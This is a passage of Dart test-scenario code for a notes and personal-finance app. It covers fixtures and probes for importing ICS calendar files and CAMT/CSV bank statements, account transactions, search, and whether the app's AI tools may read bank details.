        <CdtDbtInd>CRDT</CdtDbtInd>
        <Sts><Cd>BOOK</Cd></Sts>
        <BookgDt><Dt>2026-04-07</Dt></BookgDt>
        <ValDt><Dt>2026-04-07</Dt></ValDt>
        <BkTxCd><Domn><Cd>PMNT</Cd><Fmly><Cd>RCDT</Cd><SubFmlyCd>ESCT</SubFmlyCd></Fmly></Domn></BkTxCd>
        <NtryDtls>
          <TxDtls>
            <Refs><EndToEndId>NOTPROVIDED</EndToEndId></Refs>
            <RltdPties>
              <Dbtr><Pty><Nm>Bea Example</Nm></Pty></Dbtr>
              <DbtrAcct><Id><IBAN>DE22100100500123456789</IBAN></Id></DbtrAcct>
            </RltdPties>
            <RmtInf><Ustrd>Parkplatz Mai</Ustrd></RmtInf>
          </TxDtls>
        </NtryDtls>
      </Ntry>
      <Ntry>
        <Amt Ccy="EUR">30.00</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-04-09</Dt></BookgDt>
        <ValDt><Dt>2026-04-10</Dt></ValDt>
        <NtryDtls>
          <TxDtls>
            <RltdPties><CdtrAcct><Id><IBAN>DE44500105175407324931</IBAN></Id></CdtrAcct></RltdPties>
          </TxDtls>
          <TxDtls>
            <RltdPties><CdtrAcct><Id><IBAN>DE02100500000054540402</IBAN></Id></CdtrAcct></RltdPties>
          </TxDtls>
        </NtryDtls>
        <AddtlNtryInf>SAMMLER</AddtlNtryInf>
      </Ntry>
      <Ntry>
        <Amt Ccy="EUR">1.00</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-04-11</Dt></BookgDt>
        <AddtlNtryInf>Gebühr</AddtlNtryInf>
      </Ntry>
    </Stmt>
  </BkToCstmrStmt>
</Document>
''';

/// [text] in Windows-1252: its characters below 256 as they are, the
/// euro sign as 0x80.
Uint8List _windows1252(String text) => Uint8List.fromList([
  for (final c in text.codeUnits)
    if (c == 0x20ac)
      0x80
    else if (c < 0x100)
      c
    else
      throw ArgumentError.value(text, 'text', 'not Windows-1252'),
]);

/// The inputs of the `calendar-files` scenario, by name; `own.ics`,
/// the app's own export, is added while it is built.
final _calendarInputs = <String, Uint8List>{
  'google.ics': _bytesOf(
    [
      'BEGIN:VCALENDAR',
      'PRODID:-//Google Inc//Google Calendar 70.9054//EN',
      'VERSION:2.0',
      'METHOD:PUBLISH',
      'BEGIN:VTIMEZONE',
      'TZID:Europe/Berlin',
      'BEGIN:DAYLIGHT',
      'DTSTART:19700329T020000',
      'RRULE:FREQ=YEARLY;BYMONTH=3;BYDAY=-1SU',
      'END:DAYLIGHT',
      'END:VTIMEZONE',
      'BEGIN:VEVENT',
      'DTSTART;TZID=Europe/Berlin:20260601T090000',
      'DTEND;TZID=Europe/Berlin:20260601T093000',
      'RRULE:FREQ=WEEKLY;BYDAY=MO;UNTIL=20261231T225959Z',
      'UID:standup@google.com',
      r'DESCRIPTION:Bring the notes\; and the coffee\nfrom C:\\coffee\, th',
      ' e blue one ☐ milk',
      r'LOCATION:Room 4\, second floor',
      'STATUS:CONFIRMED',
      'SUMMARY:Stand-up',
      'BEGIN:VALARM',
      'ACTION:DISPLAY',
      'DESCRIPTION:This is an event reminder',
      'TRIGGER:-P0DT0H30M0S',
      'END:VALARM',
      'END:VEVENT',
      'BEGIN:VEVENT',
      'DTSTART;VALUE=DATE:19800229',
      'DTEND;VALUE=DATE:19800301',
      'RRULE:FREQ=YEARLY',
      'UID:birthday@google.com',
      'SUMMARY:Birthday of Ben',
      'END:VEVENT',
      'BEGIN:VEVENT',
      'DTSTART:20260610T223000Z',
      'UID:flight@google.com',
      'SUMMARY:Flight',
      'END:VEVENT',
      'BEGIN:VEVENT',
      'DTSTART:20260611T090000Z',
      'UID:off@google.com',
      'STATUS:CANCELLED',
      'SUMMARY:Called off',
      'END:VEVENT',
      'BEGIN:VEVENT',
      'UID:nostart@google.com',
      'DTSTART:20260231T090000',
      'SUMMARY:No such day',
      'END:VEVENT',
      'BEGIN:VEVENT',
      'UID:busy@google.com',
      'DTSTART:20260611T090000Z',
      'END:VEVENT',
      'BEGIN:VEVENT',
      'UID:last@google.com',
      'DTSTART:20260630T090000',
      'RRULE:FREQ=MONTHLY;BYDAY=MO,TU,WE,TH,FR;BYSETPOS=-1',
      'SUMMARY:Last working day',
      'END:VEVENT',
      'BEGIN:VEVENT',
      'UID:team@google.com',
      'DTSTART:20260602T100000',
      'RRULE:FREQ=WEEKLY;BYDAY=TU',
      'EXDATE:20260609T100000',
      'SUMMARY:Team',
      'END:VEVENT',
      'BEGIN:VEVENT',
      'UID:old@google.com',
      'DTSTART;VALUE=DATE:20251224',
      'SUMMARY:Christmas Eve',
      'END:VEVENT',
      'END:VCALENDAR',
      '',
    ].join('\r\n'),
  ),
  'outlook.ics': Uint8List.fromList([
    ...utf8.encode(
      [
        'BEGIN:VCALENDAR',
        'METHOD:REQUEST',
        'BEGIN:VEVENT',
        'dtstart;tzid="(UTC+01:00) Berlin; Bern":20260602T140000',
        'SUMMARY;LANGUAGE=de-DE:Zahn\n\tarzt Dr. M',
      ].join('\n'),
    ),
    // An umlaut cut in two by a fold.
    0xc3, 0x0a, 0x20, 0xbc, 0x0a,
    ...utf8.encode(
      [
        'UID:040000008200E0\n 0074C5B7101A82E008',
        'RRULE:FREQ=MONTHLY;INTERVAL=2;BYDAY=1TU;WKST=SU',
        'END:VEVENT',
        'BEGIN:VEVENT',
        'DTSTART:20260603T080000',
        'SUMMARY:No id',
        'END:VEVENT',
        'BEGIN:VEVENT',
        'DTSTART:20260603T080000',
        'SUMMARY:No id',
        'END:VEVENT',
        'END:VCALENDAR',
        '',
      ].join('\n'),
    ),
  ]),
  'no-calendar.ics': _bytesOf('Buy milk\n'),
};

/// What the `calendar-files` scenario read and did (obf-1407).
final _calendarReads = <String, Object?>{};

/// The `calendar-files` scenario (obf-1407): what [_scenarios] says of
/// it.
void _calendarFiles(Store store) {
  final notes = Notes(store);
  final routines = Routines(store);
  final files = CalendarFiles(store);
  final work = Places(store).addArea('Work').id;
  final trip = notes.capture('Trip', place: work).id;
  final later = notes.capture('Later').id;
  final pills = routines.create(
    'Pills',
    Schedule(
      start: Day(2026, 1, 1),
      times: [_at(8), _at(20)],
      rule: Recurrence.parse('FREQ=DAILY'),
    ),
  );
  _calendarInputs['own.ics'] = _bytesOf(
    writeIcs([
      ...routineEvents(pills, 'Pills'),
      CalendarEvent(
        uid: 'routine:gone-1900@oldbrainfix',
        summary: 'Party',
        description: 'Party\nBring cake; and tea',
        start: Occurrence(Day(2026, 6, 6), _at(19)),
      ),
    ], stamp: DateTime.utc(2026, 1, 1)),
  );
  final steps = <Map<String, Object?>>[];
  List<String> step(String file, String note) {
    final bytes = _calendarInputs[file];
    if (bytes == null) throw StateError('no input $file');
    final events = files.read(bytes, wallClock: _europe);
    final made = files.importInto(note, bytes, wallClock: _europe);
    steps.add({
      'entries': store.allEntries().length,
      'events': events == null
          ? null
          : [
              for (final e in events)
                {
                  'rule': e.rule?.format(),
                  'skip': e.skip?.name,
                  'start': e.start?.key,
                  'text': e.text,
                  'title': e.title,
                  'uid': e.uid,
                  'zone': e.zone,
                },
            ],
      'file': file,
      'made': made,
    });
    return made;
  }

  step('google.ics', trip);
  step('google.ics', trip);
  final dentist = step('outlook.ics', later).first;
  routines.trashNote(dentist);
  step('outlook.ics', later);
  step('own.ics', trip);
  step('no-calendar.ics', trip);
  _calendarReads
    ..clear()
    ..addAll({
      'calendarFiles': [
        for (final (name, type) in const [
          ('Trip.ICS', 'application/octet-stream'),
          ('invite', 'Text/Calendar; method=REQUEST'),
          ('ics', 'application/octet-stream'),
          ('trip.ics.pdf', 'application/pdf'),
        ])
          CalendarFiles.isCalendarFile(name, type),
      ],
      'steps': steps,
    });
}

/// The inputs of the `account-statements` scenario, by name.
final _statementInputs = <String, Uint8List>{
  'camt053-02.xml': _bytesOf(_camt02),
  'camt053-08.xml': _bytesOf(_camt08),
  'sparkasse-utf8.csv': _bytesOf(_sparkasseUtf8),
  'sparkasse-1252.csv': _windows1252(_sparkasse1252),
  'usd-comma.csv': _bytesOf(_usdComma),
  'tab-slash.csv': _bytesOf(_tabSlash),
  'sparkasse-short.csv': _bytesOf(_sparkasseShort),
  'not-camt.xml': _bytesOf(
    '<?xml version="1.0"?>\n<rss><channel><title>News</title></channel></rss>\n',
  ),
  'one-column.csv': _bytesOf('Milk\nBread\nEggs\n'),
  'dkb.csv': _bytesOf(_dkb),
  'dkb-overlap.csv': _bytesOf(_dkbOverlap),
  'camt053-details.xml': _bytesOf(_camtDetails),
};

/// What the `account-statements` scenario read and did (obf-1247).
final _statementReads = <String, Object?>{};

Map<String, Object?> _statementRow(StatementRow r) => {
  'date': '${r.date}',
  'amount': r.amount,
  'payee': r.payee,
  'text': r.text,
  'reference': r.reference,
  'details': [
    for (final (name, value) in r.details) [name, value],
  ],
};

Map<String, Object?> _statementRows(StatementRows r) => {
  'statement': r.kind.name,
  'rows': [for (final row in r.rows) _statementRow(row)],
  'refused': r.refused,
  'pending': r.pending,
  'otherCurrency': r.otherCurrency,
  'columns': r.columns?.encode(),
};

Map<String, Object?> _statementReading(StatementReading reading) =>
    switch (reading) {
      StatementReady(:final rows) => {'kind': 'ready', ..._statementRows(rows)},
      final StatementTable t => {
        'kind': 'table',
        'separator': t.separator,
        'columns': t.columns,
        'suggested': {
          'date': t.suggested.date,
          'amount': t.suggested.amount,
          'payeeOut': t.suggested.payeeOut,
          'payeeIn': t.suggested.payeeIn,
          'text': t.suggested.text,
          'status': t.suggested.status,
          'reference': t.suggested.reference,
        },
        'preview': switch (t.suggested.columns) {
          final c? => switch (t.preview(c)) {
            final row? => _statementRow(row),
            null => null,
          },
          null => null,
        },
      },
      NoStatement() => {'kind': 'none'},
    };

/// The amounts, days and stored columns the scenario reads as written.
const _amountProbes = [
  '-12,50',
  '12,50-',
  '+3',
  '1.234,56 €',
  '1,234.56',
  "1'234.50 EUR",
  '1 234,5',
  '1.234',
  '1.234.567',
  '12,501',
  '12,5000',
  '12,5011',
  '.5',
  '1.5',
  '',
  'abc',
  '1.2,3,4',
  '--1',
  '+1-',
  '1-2',
  '10000000000000',
  '10000000000000,01',
  '٣',
];

const _dateProbes = [
  ' 2026-01-05 ',
  '2026-01-05T10:00:00Z',
  '2026-01-05 10:00',
  '2026-01-05X',
  '05.01.2026 10:00',
  '5.1.2026',
  '05.01.26',
  '31.2.2026',
  '5.1.026',
  '5/1/2026',
  '13/1/2026',
  '5/1/26',
  '1.2.3.4',
  '2026-1-5',
  '2024-02-29',
  '2025-02-29',
  '５.1.2026',
  '',
];

const _camtAmountProbes = [
  '12.50',
  ' 7 ',
  '4.500',
  '1.005',
  '.5',
  '5.',
  '-5',
  '1,5',
  '1000000000000000.00',
];

const _columnProbes = [
  '{"date":" Tag ","amount":"Betrag","payee":""}',
  '{"date":"Tag","amount":"Betrag","text":null,"x":1}',
  '{"amount":"Betrag","date":"Tag","payee":"Name","text":"Zweck"}',
  '',
  '[]',
  '"x"',
  '{"date":"Tag"}',
  '{"date":"","amount":"Betrag"}',
  '{"date":"Tag","amount":1}',
  '{"date":"Tag","amount":"Betrag","payee":2}',
  '{"amount":"Betrag","date":"Tag","payeeIn":"Von","payeeOut":"An",'
      '"reference":"Ref","status":"Status","text":["Zweck"," Info ","","Zweck"]}',
  '{"amount":"Betrag","date":"Tag","payee":"Name","payeeOut":"An"}',
  '{"amount":"Betrag","date":"Tag","payee":"Name","payeeIn":null}',
  '{"amount":"Betrag","date":"Tag","text":["Zweck",1]}',
  '{"amount":"Betrag","date":"Tag","text":{}}',
  '{"amount":"Betrag","date":"Tag","status":true}',
];

/// The `account-statements` scenario (obf-1247): three Accounts import
/// the statements of `inputs/`, in order; then (obf-1362) Cash reads an
/// old value of its columns, and a fourth Account, "DKB", imports a DKB
/// CSV over two Transactions typed by hand, the next overlapping one and
/// a CAMT statement of details, which `read_transactions` hands out once
/// the AI may read them.
void _accountStatements(Store store) {
  final notes = Notes(store);
  final accounts = AccountNotes(store);
  final statements = AccountStatements(store);
  final giro = notes.capture('Giro').id;
  accounts.make(giro, 'EUR');
  final checking = notes.capture('Checking').id;
  accounts.make(checking, 'USD');
  final cash = notes.capture('Cash').id;
  accounts.make(cash, 'EUR');
  AccountCategories(store)
      .setPayeeRule('REWE Markt GmbH', AccountCategoryKeys.food);
  final names = {giro: 'Giro', checking: 'Checking', cash: 'Cash'};
  final steps = <Map<String, Object?>>[];
  StatementReading read(String account, String file) {
    final input = _statementInputs[file];
    if (input == null) throw StateError('no input $file');
    final reading = statements.read(account, input);
    steps.add({
      'read': file,
      'account': names[account],
      ..._statementReading(reading),
    });
    return reading;
  }

  StatementImport imported(String account, StatementRows rows) {
    final done = statements.importRows(account, rows);
    steps.add({
      'imported': names[account],
      'added': done.added,
      'skipped': done.skipped,
      'refused': done.refused,
      'pending': done.pending,
      'otherCurrency': done.otherCurrency,
      'entries': store.allEntries().length,
    });
    return done;
  }

  StatementRows ready(StatementReading reading) => switch (reading) {
    StatementReady(:final rows) => rows,
    _ => throw StateError('not ready'),
  };
  StatementRows chosen(StatementReading reading, [ImportColumns? columns]) {
    if (reading is! StatementTable) throw StateError('no table');
    final c = columns ?? reading.suggested.columns;
    if (c == null) throw StateError('no columns');
    return reading.rowsWith(c);
  }

  final january = ready(read(giro, 'camt053-02.xml'));
  imported(giro, january);
  imported(giro, ready(read(giro, 'camt053-02.xml')));
  imported(giro, ready(read(giro, 'camt053-08.xml')));
  imported(giro, chosen(read(giro, 'sparkasse-utf8.csv')));
  final march = imported(giro, ready(read(giro, 'sparkasse-1252.csv')));
  statements.undoImport(march.added);
  steps.add({'undone': march.added, 'entries': store.allEntries().length});
  imported(giro, ready(read(giro, 'sparkasse-1252.csv')));
  read(giro, 'sparkasse-short.csv');
  imported(checking, chosen(read(checking, 'usd-comma.csv')));
  imported(
    cash,
    chosen(
      read(cash, 'tab-slash.csv'),
      const ImportColumns(
        date: 'Datum',
        amount: 'Betrag',
        payeeOut: 'Name',
        payeeIn: 'Name',
      ),
    ),
  );
  read(cash, 'tab-slash.csv');
  read(giro, 'not-camt.xml');
  read(giro, 'one-column.csv');
  // A value written before obf-1362 still reads, and an import by it
  // writes nothing new.
  store.append(
    PersonSettingKeys.entity,
    AccountStatementKeys.importColumns(cash),
    '{"amount":"Betrag","date":"Datum","payee":"Name","text":"Memo"}',
  );
  imported(cash, ready(read(cash, 'tab-slash.csv')));
  final dkb = notes.capture('DKB').id;
  accounts.make(dkb, 'EUR');
  names[dkb] = 'DKB';
  accounts
    ..add(dkb, date: Day(2026, 3, 29), amount: -250, payee: 'Café Kranz')
    ..add(dkb, date: Day(2026, 3, 26), amount: -4120, payee: 'Rewe');
  final dkbFile = read(dkb, 'dkb.csv');
  if (dkbFile is! StatementTable) throw StateError('no table');
  final suggested = dkbFile.suggested.columns;
  if (suggested == null) throw StateError('no columns');
  final texts = ImportColumns.of(
    date: suggested.date,
    amount: suggested.amount,
    payeeOut: suggested.payeeOut,
    payeeIn: suggested.payeeIn,
    text: [...suggested.text, 'Umsatztyp'],
    status: suggested.status,
    reference: suggested.reference,
  );
  if (texts == null) throw StateError('no columns');
  steps.add({
    'columns': texts.encode(),
    'preview': switch (dkbFile.preview(texts)) {
      final row? => _statementRow(row),
      null => null,
    },
  });
  imported(dkb, dkbFile.rowsWith(suggested));
  imported(dkb, ready(read(dkb, 'dkb-overlap.csv')));
  imported(dkb, ready(read(dkb, 'camt053-details.xml')));
  String transactionsRead() =>
      store.askTool('read_transactions', {'note': dkb}, _europe).text;
  final hidden = transactionsRead();
  statements.setAiReadsDetails(true);
  final handed = transactionsRead();
  steps.add({
    'readTransactions': hidden,
    'aiReadsDetails': statements.aiReadsDetails,
    'readTransactionsOn': handed,
  });
  _statementReads['steps'] = steps;
  _statementReads['accounts'] = {
    for (final MapEntry(key: id, value: name) in names.entries)
      name: {
        'balance': accounts.balance(id),
        'columns': statements.importColumns(id)?.encode(),
        'transactions': [
          for (final t in accounts.transactions(id))
            {
              'id': t.id,
              'date': '${t.date}',
              'amount': t.amount,
              'payee': t.payee,
              'category': t.category,
              'text': t.text,
              'reference': t.reference,
              'details': [
                for (final (name, value) in t.details) [name, value],
              ],
            },
        ],
      },
  };
  _statementReads['decoded'] = {
    for (final MapEntry(:key, :value) in _statementInputs.entries)
      key: AccountStatements.decode(value),
  };
  _statementReads['amounts'] = {
    for (final currency in ['EUR', 'KWD', 'JPY'])
      currency: {
        for (final p in _amountProbes)
          p: AccountStatements.csvAmount(p, currency),
      },
  };
  _statementReads['dates'] = {
    for (final monthFirst in [false, true])
      '$monthFirst': {
        for (final p in _dateProbes)
          p: AccountStatements.csvDate(p, monthFirst: monthFirst)?.toString(),
      },
  };
  _statementReads['camtAmounts'] = {
    for (final p in _camtAmountProbes)
      p: AccountStatements.camtAmount(p, 'EUR'),
  };
  _statementReads['storedColumns'] = {
    for (final p in _columnProbes) p: ImportColumns.read(p)?.encode(),
  };
  _transactionSearch(store, dkb);
}

/// What the `account-statements` scenario searches for once its
/// statements are in (obf-1362): payees, texts, references, the values
/// of bank details and their names, an amount either way, words of two
/// Transactions' texts, and one written only later.
const _transactionQueries = [
  '',
  'Stadtwerke',
  'müller',
  'REWE',
  'Gehalt',
  'SAL-2026-03',
  'e2e-strom',
  'M-4711',
  'DE98ZZZ',
  'MOBIL-0815',
  'Ausgang',
  'Mandatsreferenz',
  'Wertstellung',
  '54,99',
  '-54.99',
  'kranz kaffee',
  'parkplatz 40,00',
  'Buchhandlung',
  'Oma',
];

/// The searches of the `account-statements` scenario (obf-1362, ADR
/// 0090), kept under `search`: what [Search] finds with and without the
/// bank details and what [AccountNotes.transactionsMatching] finds in
/// DKB, before and after an Account not Mine is added and a Transaction
/// added, edited and removed; what `find_notes` and `read_transactions`
/// with a search hand out while the AI reads the bank details and once
/// it does not, and with DKB Hidden from AI.
void _transactionSearch(Store store, String dkb) {
  final notes = Notes(store);
  final accounts = AccountNotes(store);
  final statements = AccountStatements(store);
  Map<String, Object?> searched() {
    final search = Search(store);
    final quiet = Search(store, bankDetails: false);
    return {
      'notes': {
        for (final q in _transactionQueries)
          q: [for (final n in search.notes(q)) n.id],
      },
      'withoutDetails': {
        for (final q in _transactionQueries)
          q: [for (final n in quiet.notes(q)) n.id],
      },
      'matching': {
        for (final q in _transactionQueries)
          q: [for (final t in accounts.transactionsMatching(dkb, q)) t.id],
      },
      'matchingWithoutDetails': {
        for (final q in _transactionQueries)
          q: [
            for (final t in accounts.transactionsMatching(
              dkb,
              q,
              bankDetails: false,
            ))
              t.id,
          ],
      },
    };
  }

  Map<String, Object?> asked() => {
    'aiReadsDetails': statements.aiReadsDetails,
    'findNotes': store.askTool('find_notes', {
      'words': ['MOBIL-0815', 'Stadtwerke', 'SAL-2026-03', 'Wertstellung'],
    }, _europe).text,
    'readTransactions': {
      for (final q in ['mobil', 'ausgang', 'parkplatz', ''])
        q: store.askTool('read_transactions', {
          'note': dkb,
          'search': q,
        }, _europe).text,
    },
  };
  final before = searched();
  final on = asked();
  statements.setAiReadsDetails(false);
  final off = asked();
  final held = notes.capture('Anna savings').id;
  accounts.make(held, 'EUR');
  accounts.setMine(held, false);
  accounts.add(held, date: Day(2026, 4, 12), amount: 5000, payee: 'Oma Erna');
  final late = accounts.add(
    dkb,
    date: Day(2026, 4, 12),
    amount: -1990,
    payee: 'Buchladen',
    text: 'Roman',
  );
  accounts.editTransaction(
    late.id,
    date: Day(2026, 4, 12),
    amount: -1990,
    payee: 'Buchhandlung',
    text: 'Roman',
  );
  accounts.trashTransaction(
    accounts.transactions(dkb).firstWhere((t) => t.payee == 'Stadtwerke').id,
  );
  final after = searched();
  store.setHiddenFromAi(dkb, true);
  final hidden = asked();
  store.setHiddenFromAi(dkb, false);
  _statementReads['search'] = {
    'before': before,
    'aiOn': on,
    'aiOff': off,
    'after': after,
    'hidden': hidden,
  };
}

/// What the `accounts` scenario read after each of its steps (obf-1245).
final _accountsReads = <String, Object?>{};

/// The `accounts` scenario (obf-1245).
void _accounts(Store store) {
  final notes = Notes(store);
  final accounts = AccountNotes(store);
  final giro = notes.capture('Giro\nThe current account at the bank').id;
  final yen = notes.capture('Tokyo trip').id;
  final dinar = notes.capture('Kuwait').id;
  final old = notes.capture('Old book').id;
  final plain = notes.capture('Buy bread').id;
  final packing = notes.capture('Packing').id;
  Checklists(store).make(packing);
  final all = [giro, yen, dinar, old, plain, packing];
  final steps = <Map<String, Object?>>[];
  _accountsReads['steps'] = steps;
  Map<String, Object?> transaction(AccountTransaction t) => {
    'id': t.id,
    'note': t.noteId,
    'date': '${t.date}',
    'amount': t.amount,
    'payee': t.payee,
    'category': t.category,
    'text': t.text,
    'written': t.written.toUtc().toIso8601String(),
    'trashed': t.isTrashed,
    'transfer': t.isTransfer,
  };
  Map<String, Object?> month(AccountMonth m) => {
    'month': m.month,
    'income': m.income,
    'spending': m.spending,
    'categories': [
      for (final MapEntry(:key, :value) in m.categories.entries)
        {'category': key, 'sum': value},
    ],
  };
  List<Object?> totals(List<String> ids) => [
    for (final t in accounts.totals(ids))
      {'currency': t.currency, 'balance': t.balance},
  ];
  void step(String name) => steps.add({
    'step': name,
    'notes': {
      for (final id in all)
        id: {
          'kind': NoteKinds(store).of(id).name,
          'mayMake': accounts.mayMake(id),
          'mayAddTo': accounts.mayAddTo(id),
          'account': switch (accounts.byNote(id)) {
            null => null,
            final a => {'currency': a.currency, 'decimals': a.decimals},
          },
          'transactions': [
            for (final t in accounts.transactions(id)) transaction(t),
          ],
          'balance': accounts.balance(id),
          'months': [for (final m in accounts.months(id)) month(m)],
        },
    },
    'accounts': accounts.accounts(),
    'totals': totals(accounts.accounts()),
  });
  step('notes');
  accounts.make(giro, 'EUR');
  accounts.make(yen, 'JPY');
  accounts.make(dinar, 'KWD');
  accounts.make(old, 'EUR');
  step('made');
  final refused = <String>[];
  _accountsReads['refused'] = refused;
  void refuse(String what, void Function() body) {
    try {
      body();
    } on ArgumentError {
      refused.add(what);
    } on StateError {
      refused.add(what);
    }
  }

  refuse('lower case', () => accounts.make(plain, 'eur'));
  refuse('four letters', () => accounts.make(plain, 'EURO'));
  refuse('no currency', () => accounts.make(plain, ''));
  refuse('made twice', () => accounts.make(giro, 'EUR'));
  refuse('a Checklist', () => accounts.make(packing, 'EUR'));
  refuse(
    'a Plain Note',
    () => accounts.add(plain, date: Day(2026, 1, 5), amount: 100),
  );
  refuse(
    'beyond 10^15',
    () => accounts.add(
      giro,
      date: Day(2026, 1, 5),
      amount: AccountNotes.maxAmount + 1,
    ),
  );
  refuse(
    'two lines',
    () => accounts.add(
      giro,
      date: Day(2026, 1, 5),
      amount: 100,
      payee: 'Bakery\nSecond',
    ),
  );
  final salary = accounts.add(
    giro,
    date: Day(2026, 1, 31),
    amount: 250000,
    payee: 'Employer',
    category: 'Salary',
  );
  final bread = accounts.add(
    giro,
    date: Day(2026, 2, 2),
    amount: -350,
    payee: ' Bakery ',
    category: 'Food',
    text: 'Rye bread',
  );
  final apples = accounts.add(
    giro,
    date: Day(2026, 2, 2),
    amount: -120,
    payee: 'Market',
    category: '🍎',
  );
  final moved = accounts.add(
    giro,
    date: Day(2026, 2, 10),
    amount: -50000,
    category: AccountKeys.transferCategory,
    text: 'To savings',
  );
  final wide = accounts.add(
    giro,
    date: Day(2026, 2, 12),
    amount: -999,
    category: 'Ａ',
  );
  final late = accounts.add(
    giro,
    date: Day(2026, 1, 3),
    amount: AccountNotes.maxAmount,
    payee: 'Lottery',
    category: '',
  );
  accounts.add(yen, date: Day(2026, 3, 1), amount: -1500, payee: 'Ramen');
  accounts.add(dinar, date: Day(2026, 3, 1), amount: 12345);
  accounts.add(old, date: Day(2025, 12, 31), amount: -AccountNotes.maxAmount);
  step('added');
  accounts.editTransaction(
    bread.id,
    date: Day(2026, 2, 3),
    amount: -380,
    payee: 'Bakery',
    category: 'Food',
  );
  accounts.trashTransaction(apples.id);
  step('changed');
  accounts.restoreTransaction(apples.id);
  accounts.trashTransaction(late.id);
  refuse(
    'a removed one changed',
    () => accounts.editTransaction(late.id, date: Day(2026, 1, 3), amount: 1),
  );
  refuse(
    'one not removed restored',
    () => accounts.restoreTransaction(bread.id),
  );
  refuse('no Transaction', () => accounts.trashTransaction(giro));
  step('restored');
  // Values as no app writes them.
  void raw(String id, Map<String, String?> fields) => store.batch(() {
    for (final MapEntry(:key, :value) in fields.entries) {
      store.append(id, key, value);
    }
  });
  Map<String, String?> of(String note, String date, String amount) => {
    TransactionKeys.type: TransactionKeys.typeTransaction,
    TransactionKeys.note: note,
    TransactionKeys.date: date,
    TransactionKeys.amount: amount,
  };
  raw('transaction:dot', of(giro, '2026-02-20', '1.5'));
  raw('transaction:zeros', of(giro, '2026-02-20', '007'));
  raw('transaction:minus-zero', of(giro, '2026-02-20', '-0'));
  raw('transaction:beyond', of(giro, '2026-02-20', '1000000000000001'));
  raw('transaction:no-day', of(giro, '2026-02-30', '100'));
  raw('transaction:empty', {
    TransactionKeys.type: TransactionKeys.typeTransaction,
    TransactionKeys.note: giro,
  });
  raw('transaction:plain', of(plain, '2026-02-20', '100'));
  raw('transaction:zero', of(dinar, '2026-02-20', '0'));
  raw(old, {AccountKeys.currency: 'euro'});
  step('raw');
  _accountsReads['wide'] = transaction(
    accounts.transactionById(wide.id) ?? (throw StateError('wide')),
  );
  _accountsReads['ids'] = [salary.id, moved.id];
  _accountsReads['ranges'] = {
    for (final (name, from, until) in [
      ('february', Day(2026, 2, 1), Day(2026, 2, 28)),
      ('from', Day(2026, 2, 3), null),
      ('until', null, Day(2026, 1, 31)),
      ('none', Day(2027, 1, 1), null),
    ])
      name: [
        for (final m in accounts.months(giro, from: from, until: until))
          month(m),
      ],
  };
  // The Finances page's "This month" of every Note (obf-1283).
  _accountsReads['monthTotals'] = {
    for (final day in [
      Day(2025, 12, 1),
      Day(2026, 1, 15),
      Day(2026, 2, 28),
      Day(2026, 3, 1),
      Day(2027, 1, 1),
    ])
      '$day': [
        for (final t in accounts.monthTotals(all, day))
          {
            'currency': t.currency,
            'income': t.income,
            'spending': t.spending,
            'left': t.left,
            'mostSpent': [
              for (final (category, sum) in t.mostSpent)
                {'category': category, 'sum': sum},
            ],
          },
      ],
  };
  _accountsReads['totals'] = {
    'giro and dinar': totals([giro, dinar]),
    'twice': totals([giro, giro, plain]),
    'none': totals([]),
  };
  const currencies = ['EUR', 'JPY', 'KWD', 'XYZ', null];
  const shown = [
    0,
    1,
    -1,
    5,
    -5,
    99,
    100,
    -100,
    123456,
    -123456,
    AccountNotes.maxAmount,
    -AccountNotes.maxAmount,
    0x7fffffffffffffff,
    -0x8000000000000000,
  ];
  _accountsReads['formatted'] = [
    for (final currency in currencies)
      for (final amount in shown)
        {
          'currency': currency,
          'amount': amount,
          'point': AccountNotes.formatAmount(amount, currency),
          'comma': AccountNotes.formatAmount(
            amount,
            currency,
            decimalSign: ',',
          ),
        },
  ];
  const typed = [
    '0',
    '1',
    '-1',
    '+5',
    '01',
    '007',
    '-0',
    '1.',
    '.5',
    '1.5',
    '1,5',
    '-1.25',
    '1.234',
    '1.234,56',
    '1 000',
    ' 12 ',
    '12a',
    '',
    '-',
    '+',
    '١٢',
    '1000000000000000',
    '1000000000000001',
    '-1000000000000000',
    '-1000000000000001',
    '10000000000000.00',
    '10000000000000.01',
    '1000000000000000000000000000000000000000',
  ];
  _accountsReads['parsed'] = [
    for (final currency in currencies)
      for (final text in typed)
        {
          'currency': currency,
          'typed': text,
          'amount': AccountNotes.parseAmount(text, currency),
        },
  ];
  _accountsReads['stored'] = {
    for (final value in [
      '0',
      '-0',
      '12',
      '-12',
      '012',
      '+12',
      '1.5',
      ' 1',
      '',
      '1000000000000000',
      '1000000000000001',
      '-1000000000000000',
      '-1000000000000001',
      '99999999999999999999',
    ])
      value: AccountNotes.amountOf(value),
  };
  const limit = 0x7fffffffffffffff;
  _accountsReads['held'] = {
    'over': AccountNotes.addHeld(limit, 1),
    'under': AccountNotes.addHeld(-limit - 1, -1),
    'sum': AccountNotes.sumHeld([limit, limit, -1]),
    'down': AccountNotes.sumHeld([-limit, -limit, 1]),
    'back': AccountNotes.sumHeld([limit, 1, -10]),
  };
  _accountsReads['decimalsTable'] = AccountCurrencies.decimalsTable;
  _accountsReads['regions'] = AccountCurrencies.regions;
  _accountsReads['forRegion'] = {
    for (final region in ['DE', 'de', 'dE', 'JP', 'KW', 'XX', '', 'DEU', 'ü'])
      region: AccountCurrencies.forRegion(region),
  };
  _accountsReads['decimals'] = {
    for (final code in ['EUR', 'JPY', 'KWD', 'CLF', 'XYZ', 'eur', ''])
      code: AccountCurrencies.decimals(code),
  };
  _accountsReads['codeOf'] = {
    for (final typed in [' eur ', 'Eur', 'EURO', 'E1R', '', 'ÄBC', 'ｅｕｒ'])
      typed: AccountCurrencies.codeOf(typed),
  };
  // Bank accounts a Person holds (obf-1363, ADR 0092): the IBAN, BIC and
  // holder, Mine, a currency given later, search by IBAN.
  final bank = <String, Object?>{};
  _accountsReads['bank'] = bank;
  final bankRefused = <String>[];
  void refuseBank(String what, void Function() body) {
    try {
      body();
    } on ArgumentError {
      bankRefused.add(what);
    } on StateError {
      bankRefused.add(what);
    }
  }

  final anna = PersonNotes(store).add('Anna Weber');
  final held = accounts.addBankAccount(
    anna,
    iban: 'de89 3704 0044 0532 0130 00',
    bic: 'cobadeffxxx',
    holder: ' Anna Weber ',
  );
  final named = accounts.addBankAccount(
    anna,
    name: 'Sparkasse',
    iban: 'DE88 3704 0044 0532 0130 00',
  );
  accounts.setDetails(
    giro,
